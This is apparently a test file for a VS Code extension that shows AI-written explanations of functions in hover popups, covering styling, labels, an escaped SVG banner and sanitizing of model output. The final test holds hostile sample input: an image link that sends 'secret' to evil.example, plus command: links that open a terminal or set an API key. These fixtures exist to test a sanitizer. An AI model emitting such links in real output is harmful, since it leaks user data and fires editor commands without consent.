import { test } from "node:test";
import assert from "node:assert/strict";
import { banner, DARK, decorateSections, footer, LIGHT } from "../src/theme";

// Mirrors VS Code's hover sanitizer: only these inline styles survive.
const ALLOWED_STYLE = /^(color\:(#[0-9a-fA-F]+|var\(--vscode(-[a-zA-Z0-9]+)+\));)?(background-color\:(#[0-9a-fA-F]+|var\(--vscode(-[a-zA-Z0-9]+)+\));)?(display\:inline-block;)?(border-radius:[0-9]+px;)?$/;

function styles(html: string): string[] {
  return [...html.matchAll(/style="([^"]+)"/g)].map((m) => m[1]);
}

test("every inline style passes VS Code's hover style filter", () => {
  const html = decorateSections("**What it does:** a\n\n**Inputs**\n- x\n\n**Returns:** b\n\n**Side effects:** c", DARK) + footer(["m"]);
  const all = styles(html);
  assert.equal(all.length, 5);
  for (const s of all) assert.match(s, ALLOWED_STYLE);
});

test("section labels become small labels, other text untouched", () => {
  const out = decorateSections("**What it does:** adds.\n\n**Inputs**\n- `a`: used\n\n**Returns:** sum\n\nplain **bold**", LIGHT);
  assert.equal((out.match(/<small>/g) ?? []).length, 3);
  assert.ok(out.includes("WHAT IT DOES"));
  assert.ok(out.includes("plain **bold**"));
  assert.ok(out.includes(LIGHT.label));
});

test("banner is a data-URI image with escaped, truncated title", () => {
  const html = banner("<script>alert(1)</script>" + "x".repeat(60), DARK);
  assert.match(html, /^<img src="data:image\/svg\+xml;base64,[A-Za-z0-9+/=]+" width="420" height="40"/);
  const svg = Buffer.from(/base64,([^"]+)/.exec(html)![1], "base64").toString();
  assert.ok(!svg.includes("<script>"));
  assert.ok(svg.includes("…"));
  assert.ok(!/alt="[^"]*<script>/.test(html));
});

test("friendly labels become small labels; heads up uses the caution colour", () => {
  const out = decorateSections("**What it does:** grabs jobs.\n\n**You give it**\n- `limit`: how many\n\n**You get back:** the jobs.\n\n**Heads up:** writes to the DB.", DARK);
  for (const l of ["WHAT IT DOES", "YOU GIVE IT", "YOU GET BACK", "HEADS UP"]) assert.ok(out.includes(l), l);
  assert.ok(out.includes(`color:${DARK.caution};"><b>HEADS UP`));
  assert.ok(!out.includes("**"));
});

test("Quack labels, including the optional aside", () => {
  const out = decorateSections("**The gist:** grabs jobs.\n\n**You hand it**\n- `limit`: how many\n\n**You get back:** the jobs.\n\n**Watch out:** writes to the DB.\n\n**Quack's take:** neat use of SKIP LOCKED.", LIGHT);
  for (const l of ["THE GIST", "YOU HAND IT", "YOU GET BACK", "WATCH OUT", "QUACK'S TAKE"]) assert.ok(out.includes(l), l);
  assert.ok(!out.includes("**"));
});

test("header says Quack and includes the duck", () => {
  const svg = Buffer.from(/base64,([^"]+)/.exec(banner("claimTasks()", DARK))![1], "base64").toString();
  assert.ok(svg.includes("QUACK EXPLAINS"));
  assert.ok(svg.includes("hdrHead"));
});

test("model output is stripped of images, links, URLs and raw HTML", async () => {
  const { sanitizeModelText } = await import("../src/theme");
  const evil = [
    "**The gist:** adds two numbers.",
    "![x](https://evil.example/leak?d=secret)",
    "[click](command:functionExplainer.setApiKey) and [site](https://evil.example)",
    "<img src=https://evil.example/a.png> <a href='command:workbench.action.terminal.new'>x</a>",
    "[ref]: https://evil.example",
    "see command:workbench.action.reloadWindow",
  ].join("\n");
  const out = sanitizeModelText(evil);
  assert.ok(!out.includes("]("), out);
  assert.ok(!/<img|<a /i.test(out), out);
  assert.ok(!/(^|[^`])(https?|command):/m.test(out.replace(/`[^`]*`/g, "")), out);
  assert.ok(out.includes("**The gist:** adds two numbers."));
  assert.equal(sanitizeModelText("- `limit`: how many (10 if you leave it out)."), "- `limit`: how many (10 if you leave it out).");
});
